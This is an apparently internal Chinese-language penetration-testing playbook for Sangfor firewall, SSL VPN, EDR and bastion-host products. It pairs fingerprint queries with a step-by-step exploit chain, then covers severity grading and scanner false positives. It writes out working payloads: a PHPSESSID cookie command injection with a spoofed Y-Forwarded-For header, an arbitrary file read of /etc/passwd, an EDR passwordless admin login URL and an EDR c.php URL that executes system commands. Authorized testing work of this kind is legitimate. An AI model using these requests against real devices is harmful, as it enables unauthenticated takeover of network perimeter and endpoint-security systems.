# 快打链产品篇：深信服（Sangfor AF/NGAF · SSL VPN · EDR · OSM）

> 来源: round16 外部研究 2026-11-14（原料 research-quickchain-domestic §四（运维工作区 samples））。设备类目标：**命令执行=边界失守=高危起**；但扫描器对深信服的「登录认证绕过」类告警假点极多（见 §5 假点专章）。

## 1. 指纹（三对一）

| 特征 | 判定 | 首打 |
|---|---|---|
| `title="SANGFOR \| NGAF"` / `Redirect.php?url=LogInOut.php`；管理面 443/51111 | AF/NGAF | loadfile.php 读 → login.cgi 注入 |
| `body="/por/login_psw.csp"`（+VDI 形态加 `body="VDI"`）；4430(https)/1000(http) | SSL VPN 独立设备 | 命令注入/SSRF 档 |
| `title="SANGFOR终端检测响应平台"` / `icon_hash="1307354852"` | EDR | 免密登录 → c.php 命令执行 |
| `/fort/portal_login`、`/protocol/session` 路径 | OSM 堡垒机 | CVE-2025-12916 |

aTrust/AC 无稳定公开指纹（未检索到）——按 `body="sangfor"` 粗筛后人工判。

## 2. 高价值链（形态级）

### 2.1 AF/NGAF 五连（CVE-2023-30802~30806；影响下界各异：30804 自 AF5.4、30805 自 AF7.0、30802/30803/30806 自 AF8.0.7，上界均 AF8.0.17；2024 仍被扫）
| 洞 | 位置 | 要点 |
|---|---|---|
| 30806 命令注入 | `login.cgi` 注入点 `PHPSESSID` | `POST /cgi-bin/login.cgi`，Cookie 头 `PHPSESSID=$(id > /fwlib/sys/virus/webui/svpn_html/x.txt)`，另带 `y-forwarded-for: 127.0.0.1` → `GET /svpn_html/x.txt` 读输出 |
| 30805 命令注入 | `LogInOut.php` | 输入直传系统命令（修一个不一定修另一个，分别验） |
| 30804 任意文件读 | `loadfile.php` | `GET /svpn_html/loadfile.php?file=/etc/./passwd`（带 y-forwarded-for），判 body 含 `root:x:0:0` |
| 30803 鉴权绕过 | 认证接口 | 伪造 `Y-Forwarded-For` 访问管理接口 |
| 30802 源码泄露 | 任意 PHP | Content-Length 无法解析时源码被转储 |

### 2.2 SSL VPN 独立设备
- 命令注入（SF-PSIRT-20220032，M7.5-M7.6.9R2）：内部接口无访问控制 → 命令执行 → 管理员；缓解=控制台收内网
- `url` 参数命令注入（CNVD-2020-57240，≤7.6.7）→ 植 webshell
- SSRF（无 CVE，M5.0-M7.6.9R2）：只证「能发请求」，**定级降一档**，不当 RCE 报

### 2.3 OSM 堡垒机——CVE-2025-12916（CVSS 9.8，<3.0.12 20241106）
- `POST /fort/portal_login`（参数 `loginUrl`）、`/protocol/session`；未认证命令执行
- POC 已公开/技术细节未公开：必须有命令副作用才算中，200 不算

### 2.4 EDR（内网横向高价值点）
- 免密登录：`GET /ui/login.php?user=admin` → 直接进后台（单独命中=未授权访问，中危）
- RCE：`GET /tool/log/c.php?strip_slashes=system&host=id` → 判返回 `uid=0` 类输出（3.2.21 以上已修）

### 2.5 覆盖面
aTrust CVE-2025-52923（≤2.4.10，ExecStartPre 篡改）；VDI 未授权 RCE（`/por/login_psw.csp`+VDI 形态）；AC RCE（2023-01 通告）；应用交付报表系统 download.php 文件读。

## 3. 链序

分流（§1）→ AF：loadfile 读配置/版本 → login.cgi 注入 → LogInOut.php → Y-Forwarded-For 绕过 → SSL VPN：形态确认 → 命令注入/SSRF → OSM：portal_login → EDR：免密 → c.php。

## 4. 判别与定级

| 链 | 算中 | 定级 | 否决 |
|---|---|---|---|
| login.cgi/LogInOut 注入 | `/svpn_html/<名>` 可读且是命令输出 | 高危 | 只回登录失败 JSON；漏带 y-forwarded-for 走不到分支 |
| loadfile | 读到 passwd/配置 | 中危（配置含口令哈希可升） | 固定错误页 |
| Y-Forwarded-For 绕过 | 未登录拿到业务数据 | 中高危 | 仅 302 跳登录页 |
| OSM 12916 | 命令副作用 | 高危 | 仅 200 |
| EDR c.php | uid=0 输出 | 高危 | 版本已修 |
| SSRF | 内网回连/响应差 | 中危 | 当 RCE 报=定级错误 |

## 5. 假点专章（深信服特有，上报前必查）

- **AF8.0.95 SSLVPN `login_auth.csp`「登录认证绕过」**：官方支持库明确=所有 SSL 登录都返回的**固定提示字段**被扫描器误判（2026-09-19 案）——假点
- **带外管理口「OpenSSH 8.2 高危」**：版本匹配误报（该口不支持限制 SSH 且业务口未启）——假点
- **「WAF 未拦截验证流量」**：策略问题非设备漏洞——假点
- **内置规则误匹配 URI 含 `fileupload`**：正常业务被标攻击——假点
> 口径：扫描器对深信服报「登录认证绕过/OpenSSH 版本」默认先怀疑假点，人工判别后再定。

## 6. 纪律

- **设备类不叠加**：命令执行成功即停手取证（触发自保护/重启 + 日志易被覆盖）；
- 命中即高危起步（边界失守）；读文件中危（shadow/配置含口令可升）；
- y-forwarded-for 头是多数链的前置，缺它=白打一轮。
